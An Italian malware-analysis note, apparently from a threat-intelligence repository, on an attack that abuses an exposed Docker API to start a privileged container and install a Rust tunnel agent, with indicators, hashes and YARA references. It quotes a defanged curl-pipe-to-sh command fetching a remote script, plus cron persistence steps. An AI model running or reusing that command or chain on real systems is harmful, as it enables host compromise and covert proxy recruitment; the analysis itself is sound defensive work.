# 25 — Docker API → script `sh-v1.txt` → agente Rust `td` (tunnel/pool)

Catturato il 2026-12-11 dall'origine `149.104.111[.]81`. I binari non sono nel repository.

## Catena
1. `POST /containers/create` con immagine `alpine`, `Privileged: true`, mount `/:/host`, `RestartPolicy: unless-stopped`.
2. Comando: `curl -fsL -m180 hxxps://pub-9156483da38d45109355f96a7ae12cc1[.]r2[.]dev/sh-v1.txt | TD_PROJ=dk812 sh`.
3. Lo script sceglie il binario per `uname -m` (`agent-linux`, `-x86`, `-armv6`, `-armv7`, `-arm64`), con riserva `agent-linux-stable`; scarica con python3, curl, wget o python2 (TLS senza verifica).
4. Copia in `/var/tmp/.td-agent`, avvia con `--bypass`, aggiunge cron `*/2` (riavvia se il processo non c'è) e `@reboot`.
Lo script non usa il mount `/host`: l'accesso all'host è disponibile ma in questo script non viene sfruttato.

## Agente (Rust, non impacchettato; non decompilato)
Indicatori dalle stringhe:
- `bpool-9f3kx2m8v7q1z4c6.txt` sullo stesso bucket `r2[.]dev`;
- `hxxps://td-pool-01.f1push-eino.workers[.]dev/pool` e `888317[.]xyz`;
- variabili `TD_HOST`, `TD_PORT`, `TD_TUNPORT`, `TD_TUNPROTO`, `TD_WSGATE`, `TD_PROJ`; trasporto WSS; porte locali `127.0.0.1:18445` e `:19443`.
Dalle stringhe sembra un nodo di tunnel/proxy che prende l'elenco dei server da un "pool": è un'inferenza, il protocollo non è stato analizzato.

## Campioni
| File | Byte | SHA-256 |
|---|---:|---|
| `docker_agent-linux-armv6` | 1483972 | `139311d8ebe6ba75ae68e7500c0d5769516ec27380fb62e9733a4bf1d3794315` |
| `docker_agent-linux-x86` | 1602100 | `6bed2ead4f9c24b497827e708ee9012cd239ba9a8b11f8a6a12757b76925184d` |
| `docker_sh-v1.txt` | 2194 | `7b9f64927e03e0b72a5dc132c4ade2e9f4fadb9ffd25ad946ef4573959f4f18e` |
| `docker_agent-linux-armv7` | 1425016 | `947550f1e77b42163264e9dc1e4fb8c1276b3c17d331719da1198c9c0892bdc7` |
| `docker_agent-linux` | 1678000 | `a6678c9b8b0cecd48ff53eac3d0bbadfa2468d17131b792cb4b8d8909ff9c9d8` |
| `docker_agent-linux-arm64` | 1387952 | `ed45074a2ebe8e8a227c87951cb3699ef058885554dcd9b566db8554a90afe6a` |

## Rilevamento
Regole YARA in `yara/docker_td_agent.yar`; IOC in `ioc_feeds/`.
